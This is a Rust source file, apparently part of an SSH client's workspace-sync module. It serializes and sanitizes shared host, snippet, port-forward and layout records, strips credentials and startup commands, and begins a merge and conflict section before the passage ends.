// IMPORTANT SECURITY INVARIANT:
// This module MUST NOT import `crate::vault` or touch `keys_dir`.
// Shared records strictly exclude `user`, passwords, keys, auth bindings,
// `startup_command`, `env_vars`, and runtime statuses.

use crate::host_store::{HostEntry, HostSource};
use crate::resources::{
    topology_content_eq, MachineGroup, MachineTag, PortForwardingRule, ResourcesStoreData,
    SavedPaneNode, SavedWorkspace, SavedWorkspaceTab, SnippetItem, SnippetPackage, TopologyDiagram,
};
use crate::workspace_store::{
    mark_orphaned_host, prune_expired_orphans, SyncScopeConfig, WorkspaceBindingsStore,
    WorkspaceMeta, PERSONAL_WORKSPACE_ID, WORKSPACE_SCHEMA_VERSION,
};
use serde::{Deserialize, Serialize};
use serde_json::{Map, Value};
use std::collections::{BTreeMap, BTreeSet};
use std::path::{Path, PathBuf};

pub const MAX_SYNC_FILE_BYTES: usize = 2 * 1024 * 1024;
pub const MAX_SYNC_FILES: usize = 2_000;
pub const SYNC_ENTITY_DIRS: [&str; 5] = [
    "machines",
    "topologies",
    "snippets",
    "port-forwards",
    "layouts",
];

fn default_true() -> bool {
    true
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
pub struct SharedWorkspaceManifest {
    pub schema_version: u32,
    pub workspace_id: String,
    pub name: String,
    #[serde(default)]
    pub remark: String,
    #[serde(default)]
    pub groups: Vec<MachineGroup>,
    #[serde(default)]
    pub tags: Vec<MachineTag>,
    #[serde(default)]
    pub snippet_packages: Vec<SnippetPackage>,
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
pub struct SharedMachineRecord {
    pub id: String,
    pub alias: String,
    pub hostname: String,
    pub port: u16,
    #[serde(default)]
    pub group: String,
    #[serde(default)]
    pub remark: String,
    #[serde(default)]
    pub tags: Vec<String>,
    #[serde(default)]
    pub jump_host_id: Option<String>,
    #[serde(default)]
    pub default_sftp_path: String,
    #[serde(default)]
    pub agent_forwarding_hint: bool,
    #[serde(default)]
    pub suggested_identity_name: Option<String>,
    #[serde(default)]
    pub created_date: u64,
    // Intentionally excluded: user, auth_method, identity_id, ssh_key_id,
    // identity_file, identity_agent, proxy_profile_id, startup_command,
    // env_vars, show_status, selected_network_interface, selected_volume_device, note.
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
pub struct SharedPortForwardRecord {
    pub id: String,
    pub name: String,
    #[serde(default)]
    pub remark: String,
    pub mode: String,
    pub machine_id: String,
    pub local_host: String,
    pub local_port: u16,
    pub remote_host: String,
    pub remote_port: u16,
    pub target_host: String,
    pub target_port: u16,
    #[serde(default = "default_true")]
    pub auto_reconnect: bool,
    #[serde(default)]
    pub created_date: u64,
    // Intentionally excluded: auto_start, connection_proxy_profile_id, runtime status fields.
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
pub struct SharedSnippetRecord {
    pub id: String,
    pub name: String,
    #[serde(default)]
    pub remark: String,
    pub code: String,
    #[serde(default)]
    pub package_id: Option<String>,
    #[serde(default)]
    pub created_date: u64,
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq)]
#[serde(rename_all = "camelCase")]
pub struct SharedTerminalLayoutRecord {
    pub id: String,
    pub name: String,
    #[serde(default)]
    pub remark: String,
    #[serde(default)]
    pub tabs: Vec<SavedWorkspaceTab>,
    #[serde(default)]
    pub active_tab_index: usize,
    #[serde(default)]
    pub created_date: u64,
}

pub type SharedTopologyRecord = TopologyDiagram;

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq)]
#[serde(rename_all = "camelCase")]
pub struct CanonicalWorkspaceSnapshot {
    pub manifest: SharedWorkspaceManifest,
    #[serde(default)]
    pub machines: BTreeMap<String, SharedMachineRecord>,
    #[serde(default)]
    pub notes: BTreeMap<String, String>,
    #[serde(default)]
    pub topologies: BTreeMap<String, SharedTopologyRecord>,
    #[serde(default)]
    pub snippets: BTreeMap<String, SharedSnippetRecord>,
    #[serde(default)]
    pub port_forwards: BTreeMap<String, SharedPortForwardRecord>,
    #[serde(default)]
    pub layouts: BTreeMap<String, SharedTerminalLayoutRecord>,
}

pub fn validate_entity_filename_id(id: &str) -> Result<(), String> {
    if id.is_empty() {
        return Err("Entity ID cannot be empty".to_string());
    }
    if id.len() > 128 {
        return Err(format!("Entity ID exceeds 128 characters: {}", id.len()));
    }
    if id.starts_with('.') || id.ends_with('.') || id.contains("..") {
        return Err(format!("Invalid entity ID '{id}'"));
    }
    if !id
        .chars()
        .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | ':' | '-'))
    {
        return Err(format!("Invalid characters in entity ID '{id}'"));
    }
    Ok(())
}

pub fn encode_fs_id(id: &str) -> Result<String, String> {
    validate_entity_filename_id(id)?;
    Ok(id.replace(':', "__"))
}

pub fn decode_fs_id(encoded: &str) -> Result<String, String> {
    validate_entity_filename_id(encoded)?;
    Ok(encoded.replace("__", ":"))
}

pub fn canonicalize_json_value(value: &Value) -> Value {
    match value {
        Value::Object(map) => {
            let mut sorted: BTreeMap<String, Value> = BTreeMap::new();
            for (k, v) in map {
                sorted.insert(k.clone(), canonicalize_json_value(v));
            }
            let mut out = Map::with_capacity(sorted.len());
            for (k, v) in sorted {
                out.insert(k, v);
            }
            Value::Object(out)
        }
        Value::Array(items) => Value::Array(items.iter().map(canonicalize_json_value).collect()),
        other => other.clone(),
    }
}

pub fn to_canonical_json<T: Serialize>(value: &T) -> Result<String, String> {
    let raw = serde_json::to_value(value).map_err(|e| e.to_string())?;
    let canonical = canonicalize_json_value(&raw);
    let mut rendered = serde_json::to_string_pretty(&canonical).map_err(|e| e.to_string())?;
    if !rendered.ends_with('\n') {
        rendered.push('\n');
    }
    Ok(rendered)
}

pub fn normalize_note_markdown(raw: &str) -> String {
    let lf = raw.replace("\r\n", "\n").replace('\r', "\n");
    if lf.trim().is_empty() {
        return String::new();
    }
    let trimmed_end = lf.trim_end_matches('\n');
    format!("{trimmed_end}\n")
}

fn normalize_tags(tags: &[String]) -> Vec<String> {
    let mut set = BTreeSet::new();
    for tag in tags {
        let clean = tag.trim();
        if !clean.is_empty() {
            set.insert(clean.to_string());
        }
    }
    set.into_iter().collect()
}

pub fn sanitize_saved_pane_node(node: &SavedPaneNode) -> SavedPaneNode {
    match node {
        SavedPaneNode::Leaf {
            kind,
            host_id,
            quick_host,
            title,
            ..
        } => {
            let safe_quick = quick_host.as_ref().map(|qh| {
                let mut cloned = qh.clone();
                cloned.user = String::new();
                cloned
            });
            SavedPaneNode::Leaf {
                kind: kind.clone(),
                host_id: host_id.clone(),
                quick_host: safe_quick,
                title: title.clone(),
                startup_command: None,
            }
        }
        SavedPaneNode::Split {
            direction,
            ratio,
            first,
            second,
        } => SavedPaneNode::Split {
            direction: direction.clone(),
            ratio: *ratio,
            first: Box::new(sanitize_saved_pane_node(first)),
            second: Box::new(sanitize_saved_pane_node(second)),
        },
    }
}

fn sanitize_layout_record(mut layout: SharedTerminalLayoutRecord) -> SharedTerminalLayoutRecord {
    layout.tabs = layout
        .tabs
        .into_iter()
        .map(|tab| SavedWorkspaceTab {
            title: tab.title,
            root: sanitize_saved_pane_node(&tab.root),
        })
        .collect();
    layout
}

fn check_file_size(path: &str, content: &str) -> Result<(), String> {
    if content.len() > MAX_SYNC_FILE_BYTES {
        return Err(format!(
            "Sync file '{path}' exceeds the 2 MB limit ({} bytes)",
            content.len()
        ));
    }
    Ok(())
}

pub fn snapshot_to_files(
    snapshot: &CanonicalWorkspaceSnapshot,
) -> Result<BTreeMap<String, String>, String> {
    snapshot_to_scoped_files(snapshot, &SyncScopeConfig::default())
}

pub fn snapshot_to_scoped_files(
    snapshot: &CanonicalWorkspaceSnapshot,
    scopes: &SyncScopeConfig,
) -> Result<BTreeMap<String, String>, String> {
    let eff = scopes.effective();
    let mut files = BTreeMap::new();

    let mut manifest = snapshot.manifest.clone();
    manifest.schema_version = WORKSPACE_SCHEMA_VERSION;
    if eff.machines {
        manifest.groups.sort_by(|a, b| a.id.cmp(&b.id));
        manifest.tags.sort_by(|a, b| a.id.cmp(&b.id));
    } else {
        manifest.groups.clear();
        manifest.tags.clear();
    }
    if eff.snippets {
        manifest.snippet_packages.sort_by(|a, b| a.id.cmp(&b.id));
    } else {
        manifest.snippet_packages.clear();
    }
    files.insert("workspace.json".to_string(), to_canonical_json(&manifest)?);

    if eff.machines {
        for (id, machine) in &snapshot.machines {
            if id.starts_with("sshcfg:") {
                continue;
            }
            let stem = encode_fs_id(id)?;
            let mut normalized = machine.clone();
            normalized.tags = normalize_tags(&normalized.tags);
            files.insert(
                format!("machines/{stem}.json"),
                to_canonical_json(&normalized)?,
            );
        }
    }

    if eff.notes {
        for (id, note) in &snapshot.notes {
            if id.starts_with("sshcfg:") || !snapshot.machines.contains_key(id) {
                continue;
            }
            let clean = normalize_note_markdown(note);
            if clean.is_empty() {
                continue;
            }
            let stem = encode_fs_id(id)?;
            files.insert(format!("machines/{stem}.md"), clean);
        }
    }

    if eff.topologies {
        for (id, topo) in &snapshot.topologies {
            let stem = encode_fs_id(id)?;
            let mut normalized = topo.clone();
            normalized.updated_date = 0;
            files.insert(
                format!("topologies/{stem}.json"),
                to_canonical_json(&normalized)?,
            );
        }
    }

    if eff.snippets {
        for (id, snip) in &snapshot.snippets {
            let stem = encode_fs_id(id)?;
            files.insert(format!("snippets/{stem}.json"), to_canonical_json(snip)?);
        }
    }

    if eff.port_forwards {
        for (id, pf) in &snapshot.port_forwards {
            let stem = encode_fs_id(id)?;
            files.insert(
                format!("port-forwards/{stem}.json"),
                to_canonical_json(pf)?,
            );
        }
    }

    if eff.layouts {
        for (id, layout) in &snapshot.layouts {
            let stem = encode_fs_id(id)?;
            let safe = sanitize_layout_record(layout.clone());
            files.insert(format!("layouts/{stem}.json"), to_canonical_json(&safe)?);
        }
    }

    if files.len() > MAX_SYNC_FILES {
        return Err(format!(
            "Workspace exceeds max sync file limit ({MAX_SYNC_FILES})"
        ));
    }
    for (path, content) in &files {
        check_file_size(path, content)?;
    }

    Ok(files)
}

pub fn files_to_snapshot(
    files: &BTreeMap<String, String>,
    fallback_meta: &WorkspaceMeta,
) -> Result<CanonicalWorkspaceSnapshot, String> {
    if files.len() > MAX_SYNC_FILES {
        return Err(format!(
            "Remote workspace exceeds max sync file limit ({MAX_SYNC_FILES} files, got {})",
            files.len()
        ));
    }
    for (path, content) in files {
        check_file_size(path, content)?;
    }

    let manifest: SharedWorkspaceManifest = if let Some(raw) = files.get("workspace.json") {
        let mut parsed: SharedWorkspaceManifest = serde_json::from_str(raw)
            .map_err(|e| format!("Failed to parse workspace.json: {e}"))?;
        if parsed.schema_version > WORKSPACE_SCHEMA_VERSION {
            return Err(format!(
                "Unsupported workspace schema version {} (max supported: {WORKSPACE_SCHEMA_VERSION})",
                parsed.schema_version
            ));
        }
        parsed.groups.sort_by(|a, b| a.id.cmp(&b.id));
        parsed.tags.sort_by(|a, b| a.id.cmp(&b.id));
        parsed.snippet_packages.sort_by(|a, b| a.id.cmp(&b.id));
        parsed
    } else {
        SharedWorkspaceManifest {
            schema_version: WORKSPACE_SCHEMA_VERSION,
            workspace_id: fallback_meta.id.clone(),
            name: fallback_meta.name.clone(),
            remark: fallback_meta.remark.clone(),
            groups: Vec::new(),
            tags: Vec::new(),
            snippet_packages: Vec::new(),
        }
    };

    let mut snap = CanonicalWorkspaceSnapshot {
        manifest,
        machines: BTreeMap::new(),
        notes: BTreeMap::new(),
        topologies: BTreeMap::new(),
        snippets: BTreeMap::new(),
        port_forwards: BTreeMap::new(),
        layouts: BTreeMap::new(),
    };

    for (rel_path, content) in files {
        if rel_path == "workspace.json" {
            continue;
        }
        let Some((dir, file_name)) = rel_path.split_once('/') else {
            continue;
        };
        if file_name.contains('/') || file_name.contains('\\') || file_name.contains("..") {
            return Err(format!("Unsafe sync file path: {rel_path}"));
        }
        match dir {
            "machines" => {
                if let Some(stem) = file_name.strip_suffix(".json") {
                    validate_entity_filename_id(stem)?;
                    let mut rec: SharedMachineRecord = serde_json::from_str(content)
                        .map_err(|e| format!("Failed to parse {rel_path}: {e}"))?;
                    if rec.id.starts_with("sshcfg:") {
                        continue;
                    }
                    validate_entity_filename_id(&rec.id)?;
                    rec.tags = normalize_tags(&rec.tags);
                    snap.machines.insert(rec.id.clone(), rec);
                } else if let Some(stem) = file_name.strip_suffix(".md") {
                    let decoded_id = decode_fs_id(stem)?;
                    if decoded_id.starts_with("sshcfg:") {
                        continue;
                    }
                    let clean = normalize_note_markdown(content);
                    if !clean.is_empty() {
                        snap.notes.insert(decoded_id, clean);
                    }
                }
            }
            "topologies" => {
                if let Some(stem) = file_name.strip_suffix(".json") {
                    validate_entity_filename_id(stem)?;
                    let mut rec: SharedTopologyRecord = serde_json::from_str(content)
                        .map_err(|e| format!("Failed to parse {rel_path}: {e}"))?;
                    validate_entity_filename_id(&rec.id)?;
                    rec.updated_date = 0;
                    snap.topologies.insert(rec.id.clone(), rec);
                }
            }
            "snippets" => {
                if let Some(stem) = file_name.strip_suffix(".json") {
                    validate_entity_filename_id(stem)?;
                    let rec: SharedSnippetRecord = serde_json::from_str(content)
                        .map_err(|e| format!("Failed to parse {rel_path}: {e}"))?;
                    validate_entity_filename_id(&rec.id)?;
                    snap.snippets.insert(rec.id.clone(), rec);
                }
            }
            "port-forwards" => {
                if let Some(stem) = file_name.strip_suffix(".json") {
                    validate_entity_filename_id(stem)?;
                    let rec: SharedPortForwardRecord = serde_json::from_str(content)
                        .map_err(|e| format!("Failed to parse {rel_path}: {e}"))?;
                    validate_entity_filename_id(&rec.id)?;
                    snap.port_forwards.insert(rec.id.clone(), rec);
                }
            }
            "layouts" => {
                if let Some(stem) = file_name.strip_suffix(".json") {
                    validate_entity_filename_id(stem)?;
                    let rec: SharedTerminalLayoutRecord = serde_json::from_str(content)
                        .map_err(|e| format!("Failed to parse {rel_path}: {e}"))?;
                    validate_entity_filename_id(&rec.id)?;
                    snap.layouts
                        .insert(rec.id.clone(), sanitize_layout_record(rec));
                }
            }
            _ => {}
        }
    }

    // Drop notes referencing machines not present in the snapshot
    snap.notes.retain(|id, _| snap.machines.contains_key(id));
    Ok(snap)
}

pub fn extract_workspace_snapshot(
    ws_meta: &WorkspaceMeta,
    custom_hosts: &[HostEntry],
    resources: &ResourcesStoreData,
) -> CanonicalWorkspaceSnapshot {
    let ws_id = ws_meta.id.as_str();

    let mut groups: Vec<MachineGroup> = resources
        .groups
        .iter()
        .filter(|g| g.workspace_id == ws_id)
        .cloned()
        .collect();
    groups.sort_by(|a, b| a.id.cmp(&b.id));

    let mut tags: Vec<MachineTag> = resources
        .tags
        .iter()
        .filter(|t| t.workspace_id == ws_id)
        .cloned()
        .collect();
    tags.sort_by(|a, b| a.id.cmp(&b.id));

    let mut snippet_packages: Vec<SnippetPackage> = resources
        .snippet_packages
        .iter()
        .filter(|p| p.workspace_id == ws_id)
        .cloned()
        .collect();
    snippet_packages.sort_by(|a, b| a.id.cmp(&b.id));

    let mut machines = BTreeMap::new();
    let mut notes = BTreeMap::new();
    for h in custom_hosts {
        if h.workspace_id != ws_id
            || h.source == HostSource::SshConfig
            || h.id.starts_with("sshcfg:")
        {
            continue;
        }
        machines.insert(
            h.id.clone(),
            SharedMachineRecord {
                id: h.id.clone(),
                alias: h.alias.clone(),
                hostname: h.hostname.clone(),
                port: h.port,
                group: h.group.clone(),
                remark: h.remark.clone(),
                tags: normalize_tags(&h.tags),
                jump_host_id: h.jump_host_id.clone(),
                default_sftp_path: h.default_sftp_path.clone(),
                agent_forwarding_hint: h.agent_forwarding,
                suggested_identity_name: h.suggested_identity_name.clone(),
                created_date: h.created_date,
            },
        );
        let note = normalize_note_markdown(&h.note);
        if !note.is_empty() {
            notes.insert(h.id.clone(), note);
        }
    }

    let topologies = resources
        .topologies
        .iter()
        .filter(|t| t.workspace_id == ws_id)
        .map(|t| {
            let mut normalized = t.clone();
            normalized.updated_date = 0;
            (t.id.clone(), normalized)
        })
        .collect();

    let snippets = resources
        .snippets
        .iter()
        .filter(|s| s.workspace_id == ws_id)
        .map(|s| {
            (
                s.id.clone(),
                SharedSnippetRecord {
                    id: s.id.clone(),
                    name: s.name.clone(),
                    remark: s.remark.clone(),
                    code: s.code.clone(),
                    package_id: s.package_id.clone(),
                    created_date: s.created_date,
                },
            )
        })
        .collect();

    let port_forwards = resources
        .port_forwarding_rules
        .iter()
        .filter(|r| r.workspace_id == ws_id)
        .map(|r| {
            (
                r.id.clone(),
                SharedPortForwardRecord {
                    id: r.id.clone(),
                    name: r.name.clone(),
                    remark: r.remark.clone(),
                    mode: r.mode.clone(),
                    machine_id: r.machine_id.clone(),
                    local_host: r.local_host.clone(),
                    local_port: r.local_port,
                    remote_host: r.remote_host.clone(),
                    remote_port: r.remote_port,
                    target_host: r.target_host.clone(),
                    target_port: r.target_port,
                    auto_reconnect: r.auto_reconnect,
                    created_date: r.created_date,
                },
            )
        })
        .collect();

    let layouts = resources
        .saved_workspaces
        .iter()
        .filter(|l| l.workspace_id == ws_id)
        .map(|l| {
            (
                l.id.clone(),
                sanitize_layout_record(SharedTerminalLayoutRecord {
                    id: l.id.clone(),
                    name: l.name.clone(),
                    remark: l.remark.clone(),
                    tabs: l.tabs.clone(),
                    active_tab_index: l.active_tab_index,
                    created_date: l.created_date,
                }),
            )
        })
        .collect();

    CanonicalWorkspaceSnapshot {
        manifest: SharedWorkspaceManifest {
            schema_version: WORKSPACE_SCHEMA_VERSION,
            workspace_id: ws_meta.id.clone(),
            name: ws_meta.name.clone(),
            remark: ws_meta.remark.clone(),
            groups,
            tags,
            snippet_packages,
        },
        machines,
        notes,
        topologies,
        snippets,
        port_forwards,
        layouts,
    }
}

pub fn apply_workspace_snapshot(
    workspace_id: &str,
    snapshot: &CanonicalWorkspaceSnapshot,
    custom_hosts: &mut Vec<HostEntry>,
    resources: &mut ResourcesStoreData,
    bindings: &mut WorkspaceBindingsStore,
    now: u64,
) {
    apply_workspace_snapshot_scoped(
        workspace_id,
        snapshot,
        &SyncScopeConfig::default(),
        custom_hosts,
        resources,
        bindings,
        now,
    );
}

pub fn apply_workspace_snapshot_scoped(
    workspace_id: &str,
    snapshot: &CanonicalWorkspaceSnapshot,
    scopes: &SyncScopeConfig,
    custom_hosts: &mut Vec<HostEntry>,
    resources: &mut ResourcesStoreData,
    bindings: &mut WorkspaceBindingsStore,
    now: u64,
) {
    if workspace_id == PERSONAL_WORKSPACE_ID {
        return;
    }
    let eff = scopes.effective();

    let ws_binding = bindings
        .workspaces
        .entry(workspace_id.to_string())
        .or_default();

    if eff.machines {
        // Soft-orphan machines removed remotely; clear orphan flag for machines present
        let prev_ws_host_ids: Vec<String> = custom_hosts
            .iter()
            .filter(|h| h.workspace_id == workspace_id && !h.id.starts_with("sshcfg:"))
            .map(|h| h.id.clone())
            .collect();
        for old_id in prev_ws_host_ids {
            if !snapshot.machines.contains_key(&old_id) {
                mark_orphaned_host(ws_binding, &old_id, now);
            }
        }
        for new_id in snapshot.machines.keys() {
            if let Some(prefs) = ws_binding.host_prefs.get_mut(new_id) {
                prefs.orphaned_at = None;
            }
        }
        prune_expired_orphans(ws_binding, now);

        // Replace workspace machines (keep all other workspaces & sshcfg:* untouched)
        let mut prev_note_map: BTreeMap<String, (String, u64)> = BTreeMap::new();
        for h in custom_hosts.iter() {
            if h.workspace_id == workspace_id {
                prev_note_map.insert(h.id.clone(), (h.note.clone(), h.note_updated_at));
            }
        }
        custom_hosts.retain(|h| h.workspace_id != workspace_id || h.id.starts_with("sshcfg:"));
        for rec in snapshot.machines.values() {
            if rec.id.starts_with("sshcfg:") {
                continue;
            }
            let (next_note, note_updated_at) = if eff.notes {
                let n = snapshot
                    .notes
                    .get(&rec.id)
                    .map(|raw| normalize_note_markdown(raw))
                    .unwrap_or_default();
                let updated_at = if n.is_empty() {
                    0
                } else if let Some((prev_n, prev_at)) = prev_note_map.get(&rec.id) {
                    if normalize_note_markdown(prev_n) == n && *prev_at > 0 {
                        *prev_at
                    } else {
                        now
                    }
                } else {
                    now
                };
                (n, updated_at)
            } else {
                prev_note_map
                    .get(&rec.id)
                    .cloned()
                    .unwrap_or_else(|| (String::new(), 0))
            };

            custom_hosts.push(HostEntry {
                id: rec.id.clone(),
                alias: rec.alias.clone(),
                hostname: rec.hostname.clone(),
                user: String::new(),
                port: rec.port,
                identity_file: None,
                identity_agent: None,
                group: rec.group.clone(),
                source: HostSource::Custom,
                remark: rec.remark.clone(),
                tags: normalize_tags(&rec.tags),
                auth_method: "passwordOrKey".to_string(),
                identity_id: None,
                ssh_key_id: None,
                proxy_profile_id: None,
                jump_host_id: rec.jump_host_id.clone(),
                show_status: true,
                default_sftp_path: rec.default_sftp_path.clone(),
                selected_network_interface: None,
                selected_volume_device: None,
                agent_forwarding: rec.agent_forwarding_hint,
                startup_command: String::new(),
                env_vars: String::new(),
                note: next_note,
                note_updated_at,
                created_date: rec.created_date,
                workspace_id: workspace_id.to_string(),
                suggested_identity_name: rec.suggested_identity_name.clone(),
            });
        }

        // Replace workspace-scoped groups & tags (Personal Global collections untouched)
        resources.groups.retain(|g| g.workspace_id != workspace_id);
        for mut g in snapshot.manifest.groups.clone() {
            g.workspace_id = workspace_id.to_string();
            resources.groups.push(g);
        }

        resources.tags.retain(|t| t.workspace_id != workspace_id);
        for mut t in snapshot.manifest.tags.clone() {
            t.workspace_id = workspace_id.to_string();
            resources.tags.push(t);
        }
    }

    if eff.snippets {
        resources
            .snippet_packages
            .retain(|p| p.workspace_id != workspace_id);
        for mut p in snapshot.manifest.snippet_packages.clone() {
            p.workspace_id = workspace_id.to_string();
            resources.snippet_packages.push(p);
        }

        resources.snippets.retain(|s| s.workspace_id != workspace_id);
        for rec in snapshot.snippets.values() {
            resources.snippets.push(SnippetItem {
                id: rec.id.clone(),
                name: rec.name.clone(),
                remark: rec.remark.clone(),
                code: rec.code.clone(),
                package_id: rec.package_id.clone(),
                created_date: rec.created_date,
                workspace_id: workspace_id.to_string(),
            });
        }
    }

    if eff.topologies {
        let mut prev_topos: BTreeMap<String, TopologyDiagram> = BTreeMap::new();
        for t in resources.topologies.iter() {
            if t.workspace_id == workspace_id {
                prev_topos.insert(t.id.clone(), t.clone());
            }
        }
        resources
            .topologies
            .retain(|t| t.workspace_id != workspace_id);
        for mut topo in snapshot.topologies.values().cloned() {
            topo.workspace_id = workspace_id.to_string();
            if let Some(prev) = prev_topos.get(&topo.id) {
                topo.updated_date = if topology_content_eq(prev, &topo) && prev.updated_date > 0 {
                    prev.updated_date
                } else {
                    now
                };
            } else if topo.updated_date == 0 {
                topo.updated_date = now;
            }
            resources.topologies.push(topo);
        }
    }

    if eff.port_forwards {
        // Port forwarding rules: newly pulled rules ALWAYS get auto_start = false;
        // pre-existing local rules preserve their local prefs in workspace_bindings.json.
        let existing_pf_ids: BTreeSet<String> = resources
            .port_forwarding_rules
            .iter()
            .filter(|r| r.workspace_id == workspace_id)
            .map(|r| r.id.clone())
            .collect();
        resources
            .port_forwarding_rules
            .retain(|r| r.workspace_id != workspace_id);
        for rec in snapshot.port_forwards.values() {
            let local_prefs = if existing_pf_ids.contains(&rec.id) {
                ws_binding.port_forward_prefs.get(&rec.id).cloned()
            } else {
                None
            };
            let (auto_start, connection_proxy_profile_id) = match local_prefs {
                Some(p) => (p.auto_start, p.connection_proxy_profile_id),
                None => (false, None),
            };
            resources.port_forwarding_rules.push(PortForwardingRule {
                id: rec.id.clone(),
                name: rec.name.clone(),
                remark: rec.remark.clone(),
                mode: rec.mode.clone(),
                machine_id: rec.machine_id.clone(),
                local_host: rec.local_host.clone(),
                local_port: rec.local_port,
                remote_host: rec.remote_host.clone(),
                remote_port: rec.remote_port,
                target_host: rec.target_host.clone(),
                target_port: rec.target_port,
                connection_proxy_profile_id,
                auto_start,
                auto_reconnect: rec.auto_reconnect,
                created_date: rec.created_date,
                last_started_date: None,
                status: "idle".to_string(),
                health_status: "unknown".to_string(),
                latency_ms: None,
                reconnect_attempts: 0,
                last_checked_at: None,
                error_message: None,
                workspace_id: workspace_id.to_string(),
            });
        }
    }

    if eff.layouts {
        // Terminal Layouts: ALWAYS strip startup_command & quick_host.user
        resources
            .saved_workspaces
            .retain(|l| l.workspace_id != workspace_id);
        for rec in snapshot.layouts.values() {
            let safe = sanitize_layout_record(rec.clone());
            resources.saved_workspaces.push(SavedWorkspace {
                id: safe.id,
                name: safe.name,
                remark: safe.remark,
                tabs: safe.tabs,
                active_tab_index: safe.active_tab_index,
                created_date: safe.created_date,
                workspace_id: workspace_id.to_string(),
            });
        }
    }
}

// ============================================================================
// Part 2: 3-Way Merge, Conflict Resolution, Secret Guard, Base IO & Transport
// ============================================================================

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
pub enum SyncConflictKind {
    MachineField,
    MachineDelete,
    MachineNote,
    Topology,
    Snippet,
    PortForward,
    Layout,
    ManifestItem,
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
pub struct SyncConflict {
    pub id: String,
    pub kind: SyncConflictKind,
    pub entity_id: String,
    pub entity_name: String,
    #[serde(default)]
    pub field: Option<String>,
    pub local_preview: String,
    pub remote_preview: String,
    pub allow_keep_both_copy: bool,
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
pub enum SyncConflictResolutionChoice {
    KeepLocal,
    TakeRemote,
    KeepBothCopy,
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
pub struct SyncConflictResolution {
    pub conflict_id: String,
    pub choice: SyncConflictResolutionChoice,
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
pub struct SecretGuardFinding {
    pub id: String,
    pub file: String,
    pub line: usize,
    pub rule_id: String,
    pub masked_preview: String,
}

#[derive(Debug, Clone, Default, Serialize, Deserialize, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
pub struct SyncSummary {
    pub pulled: usize,
    pub pushed: usize,
    pub auto_merged: usize,
    pub deleted: usize,
}

#[derive(Debug, Clone)]
pub struct MergeOutcome {
    pub merged: CanonicalWorkspaceSnapshot,
    pub conflicts: Vec<SyncConflict>,
    pub summary: SyncSummary,
    pub has_local_changes_to_push: bool,
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
pub struct TransportTestResult {
    pub ok: bool,
    pub message: String,
    pub latency_ms: u64,
    pub writable: bool,
    pub empty_remote: bool,
}

#[derive(Debug, Clone, Default)]
pub struct RemotePullResult {
    pub files: BTreeMap<String, String>,
    pub warnings: Vec<String>,
    pub is_empty_remote: bool,
}

#[derive(Debug, Clone, Default)]
pub struct TransportPushResult {
    pub pushed_files: usize,
    pub commit_hash: Option<String>,
    pub non_fast_forward: bool,
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
pub struct SyncWorkspaceResult {
    pub status: String, // "synced" | "conflict" | "secretBlocked"
    pub summary: SyncSummary,
    #[serde(default)]
    pub warnings: Vec<String>,
    #[serde(default)]
    pub conflicts: Vec<SyncConflict>,
    #[serde(default)]
    pub secret_findings: Vec<SecretGuardFinding>,
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
pub struct PendingSyncChange {
    pub id: String,
    pub scope: String,
    pub entity_kind: String,
    pub entity_id: String,
    pub entity_name: String,
    pub action: String, // "added" | "modified" | "deleted"
    pub detail: String,
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
pub struct WorkspaceSyncStatus {
    pub pending_changes: usize,
    pub local_hash: String,
    pub read_only: bool,
    #[serde(default)]
    pub changes: Vec<PendingSyncChange>,
    #[serde(default)]
    pub has_base: bool,
}

fn diff_machine_field_names(a: &SharedMachineRecord, b: &SharedMachineRecord) -> String {
    let ma = machine_to_field_map(a);
    let mb = machine_to_field_map(b);
    let mut keys = BTreeSet::new();
    keys.extend(ma.keys().cloned());
    keys.extend(mb.keys().cloned());
    let changed: Vec<String> = keys
        .into_iter()
        .filter(|k| ma.get(k) != mb.get(k))
        .collect();
    if changed.is_empty() {
        "updated".to_string()
    } else {
        changed.join(", ")
    }
}

fn diff_note_detail(local_note: &str, base_note: &str) -> String {
    let l_len = local_note.chars().count() as isize;
    let b_len = base_note.chars().count() as isize;
    let delta = l_len - b_len;
    if delta > 0 {
        format!("+{delta} chars")
    } else if delta < 0 {
        format!("{delta} chars")
    } else {
        "updated".to_string()
    }
}

pub fn compute_pending_sync_changes(
    local: &CanonicalWorkspaceSnapshot,
    base: Option<&CanonicalWorkspaceSnapshot>,
    scopes: &SyncScopeConfig,
) -> Vec<PendingSyncChange> {
    let eff = scopes.effective();
    let mut changes = Vec::new();

    if eff.machines {
        // Groups
        let base_groups: BTreeMap<&str, &MachineGroup> = base
            .map(|b| b.manifest.groups.iter().map(|g| (g.id.as_str(), g)).collect())
            .unwrap_or_default();
        let local_groups: BTreeMap<&str, &MachineGroup> = local
            .manifest
            .groups
            .iter()
            .map(|g| (g.id.as_str(), g))
            .collect();
        let mut group_ids = BTreeSet::new();
        group_ids.extend(base_groups.keys().copied());
        group_ids.extend(local_groups.keys().copied());
        for id in group_ids {
            match (base_groups.get(id), local_groups.get(id)) {
                (None, Some(lg)) => changes.push(PendingSyncChange {
                    id: format!("group:{id}"),
                    scope: "machines".to_string(),
